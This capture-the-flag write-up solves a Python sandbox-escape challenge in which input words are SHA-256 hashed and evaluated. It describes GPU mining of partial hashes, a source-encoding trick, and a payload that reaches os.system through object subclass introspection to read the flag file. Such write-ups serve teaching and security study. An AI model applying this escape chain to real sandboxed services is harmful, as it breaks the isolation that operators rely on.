# hashjail Writeup

## Challenge

**Category:** pyjail  
**Author:** `@helloperson.`  
**Points:** 992  

The challenge gave us this tiny Python program:

```python
#!/usr/local/bin/python3
from hashlib import*;eval(
    b''.join(sha256(b'%r'%i).digest() for i in input().split()),
    {'__builtins__':{}}
)
```

The flag was renamed to a random path by the Dockerfile:

```dockerfile
RUN mv /srv/app/flag.txt \
    /srv/flag-$(cat /dev/urandom | tr -cd 'a-f0-9' | head -c 32).txt
```

So the final goal was effectively to execute:

```sh
cat /flag-*
```

## What does the program do?

The one-liner is easier to understand when expanded:

```python
from hashlib import sha256

words = input().split()
source = b""

for word in words:
    source += sha256(repr(word).encode()).digest()

eval(source, {"__builtins__": {}})
```

We do **not** directly submit Python code. Each space-separated word is
hashed, and the raw 32-byte SHA-256 results are joined together. Python then
tries to interpret those random-looking bytes as source code.

For example, entering:

```text
hello world
```

is roughly equivalent to asking Python to evaluate:

```python
sha256(b"'hello'").digest() + sha256(b"'world'").digest()
```

That output is almost certainly invalid Python.

There are two separate problems:

1. Raw SHA-256 output is usually not valid UTF-8.
2. Even if it decodes, we still need it to form useful Python syntax.

The empty `__builtins__` dictionary is the normal pyjail part of the
challenge. First, however, we have to make Python accept the hashes as source
code at all.

## The long hash in the description

The description contained seven concatenated SHA-256 hashes. Cracking each
32-byte block as `sha256(repr(word))` produced:

```text
this is a very descriptive challenge description
```

It was a joke rather than the exploit, but it confirmed exactly how the
challenge expected strings to be hashed.

## Key idea 1: change the source encoding

Python source files can declare their encoding in either of their first two
lines:

```python
# coding: latin-1
```

The short codec name `l4` means ISO-8859-4. Unlike UTF-8, it maps nearly every
byte directly to a character. This is perfect for us because most of the
uncontrolled SHA-256 bytes can then live harmlessly inside comments.

Python's encoding detector accepts a line shaped approximately like:

```regex
^[ \t\f]*#.*?coding[:=][ \t]*ENCODING
```

The `.*?` is important: there may be random garbage between `#` and `coding`.

I mined three input words whose hashes had these properties:

```text
hash 0: begins with "#" and ends with "\r#"
hash 1: ends with "codi"
hash 2: begins with "ng:l4"
```

The actual words were:

```text
x00004f4a47
x00931f420f
x2877dad721
```

Their hashes begin like this when concatenated:

```python
# <random first-line comment>\r
# <random second-line comment> coding:l4 <more random comment>
```

The relevant raw bytes are:

```python
b'#...\r#...coding:l4...'
```

Python detects `l4` before fully decoding the source. After that, arbitrary
non-null bytes can safely appear inside comments.

This turns the problem from:

> Find a SHA-256 digest which is entirely valid Python.

into:

> Find digests containing a few useful bytes, and hide everything else after
> `#`.

That is a much more manageable problem.

## Key idea 2: make tiny code fragments

Suppose a hash has exactly one newline and contains:

```text
<random comment bytes>\nTOKEN#<random comment bytes>
```

The random prefix is part of the previous comment. The newline ends that
comment, `TOKEN` becomes real Python, and the next `#` hides the remaining
random bytes.

For one- and two-character tokens, I searched for patterns such as:

```text
\n( #
\nt #
\n:=#
\n. #
\n[ #
\n53#
```

For a one-character string literal, I searched for:

```text
\n'a'#
\n"b"#
```

The source expression is surrounded by parentheses. Python allows comments
and newlines between tokens while an expression is inside parentheses, so the
generated source can look ridiculous but still parse:

```python
( # garbage
t # garbage
:= # garbage
( # garbage
) # garbage
...
```

## The problem with long identifiers

Names such as `__class__` or `__subclasses__` are too long to mine as one
exact hash fragment. Every additional fixed byte multiplies the work by 256.

Instead, I used short useful identifiers and split them across the boundary
between two hashes.

For example, `__self__` was made using:

```text
hash A ends with:    \n__se
hash B begins with:  lf__#
```

Because the hashes are joined with no separator, Python sees:

```python
__self__#
```

The four identifiers I needed were:

```text
__new__
__self__
mro
__dict__
```

The mined word pairs were:

```text
__new__  = x00425aa7af5e + x0000af27acb9
__self__ = x0047b2ce8b2e + x01bf74b3f2ce
mro      = x0000004eca2c + x00000201af
__dict__ = x000a155768ab + x00638b3061a9
```

These names are at most eight characters long, so a balanced split needs at
most five fixed digest bytes on either side.

## Key idea 3: bootstrap dynamic attribute access

A normal pyjail payload often starts with:

```python
().__class__.__base__.__subclasses__()
```

That is not practical here because those attribute names are long. I used a
slightly stranger route.

First:

```python
().__new__.__self__
```

`().__new__` is the tuple constructor method, and its `__self__` is the tuple
class:

```python
>>> ().__new__.__self__
<class 'tuple'>
```

The tuple class's method-resolution order contains `object`:

```python
>>> ().__new__.__self__.mro()[1]
<class 'object'>
```

The `object` class dictionary contains the generic
`__getattribute__` descriptor. Once we obtain that function, it acts like a
replacement for the removed `getattr` builtin:

```python
t = ().__new__.__self__
o = t.mro()[1]
g = o.__dict__["__getattribute__"]
```

Now long attribute names can be supplied as strings:

```python
g(o, "__subclasses__")
g(some_class, "__init__")
g(some_function, "__globals__")
```

Those strings were not placed in one large fragment. Python automatically
concatenates adjacent string literals, so this:

```python
'_' '_' 's' 'u' 'b' 'c' 'l' 'a' 's' 's' 'e' 's' '_' '_'
```

becomes:

```python
"__subclasses__"
```

Each individual `'x'` token is small enough to mine.

## The semantic payload

Ignoring all the comments and split strings, the generated expression is
equivalent to:

```python
(
    (t := ().__new__.__self__),
    (o := t.mro()[1]),
    (g := o.__dict__["__getattribute__"]),
    (c := g(o, "__subclasses__")()[3 * 53]),
    (f := g(c, "__init__")),
    g(f, "__globals__")["system"]("cat /flag-*"),
)
```

In the exact provided Python 3.13 image, subclass index `159` (`3 * 53`) is:

```python
<class 'os._wrap_close'>
```

Its `__init__` function's globals are the `os` module globals, which contain
the `system` function. The final call is therefore equivalent to:

```python
os.system("cat /flag-*")
```

## Mining the partial hashes

SHA-256 behaves like random output, so mining was a matter of hashing many
simple input words and checking for useful byte patterns.

The GPU miner used words shaped like:

```text
xSSSSCCCCCCCC
```

where:

- `SSSS` selected a search batch.
- `CCCCCCCC` was a 32-bit counter.

The challenge hashes the Python representation, so the GPU actually hashed
messages such as:

```python
b"'x0042deadbeef'"
```

The important checks looked like this conceptually:

```c
// Normal two-byte token:
// newline + token[0] + token[1] + '#'
if (one_newline &&
    digest[pos + 3] == '#' &&
    wanted_pair(digest[pos + 1], digest[pos + 2])) {
    save_candidate();
}

// One-character string:
// newline + quote + character + same quote + '#'
if (one_newline &&
    digest[pos + 4] == '#' &&
    digest[pos + 1] == digest[pos + 3]) {
    save_candidate();
}

// Second half of __self__:
if (digest_starts_with("lf__#")) {
    save_candidate();
}
```

Candidates containing null bytes or unwanted extra CR/LF bytes were rejected.
A null byte is illegal even inside a Python comment, and an accidental newline
could expose random bytes as source code.

The miner is in:

```text
miner2.cu
```

The hardest conditions fixed five digest bytes, which is roughly a 40-bit
partial preimage search. The flexible token position, two possible newline
bytes, and simultaneous searches for many targets made the smaller fragments
much cheaper.

On the GPU used for the solve, one complete 32-bit counter batch took about
two seconds. The unluckiest five-byte target, the second half of `__self__`,
appeared in batch 447.

## Building the final input

`final_build.py` reads the miner output, selects a candidate for every token,
and recreates the source exactly as the server does:

```python
source = b"".join(
    sha256(repr(token).encode()).digest()
    for token in tokens
)
```

It then writes:

```text
final_input.txt
final_source.bin
```

The completed submission contained 145 input words. Those words became 4,640
bytes of extremely ugly, but valid, Python source.

I tested it against the exact challenge image:

```sh
docker build -t hashjail-local .

cat final_input.txt |
docker run --rm -i \
  --entrypoint /bin/sh \
  hashjail-local \
  -c 'chroot /srv /app/run'
```

Local output:

```text
jail{flag_will_be_here_on_remote}
```

Finally:

```sh
nc challs.pyjail.club 27152 < final_input.txt
```

## Flag

```text
jail{c67ec43fbb97b1ab7340ac6338551fa5}
```

## Takeaway

The main trick was not breaking SHA-256. We never found a complete hash with
exactly the source code we wanted.

Instead, we:

1. Mined a source-encoding declaration.
2. Hid uncontrolled hash bytes inside comments.
3. Exposed only tiny Python tokens.
4. Split medium-sized identifiers across hash boundaries.
5. Used `object.__getattribute__` so every remaining long name could be built
   from tiny adjacent string literals.

In short: if the hashes insist on producing garbage, turn almost all of that
garbage into comments.
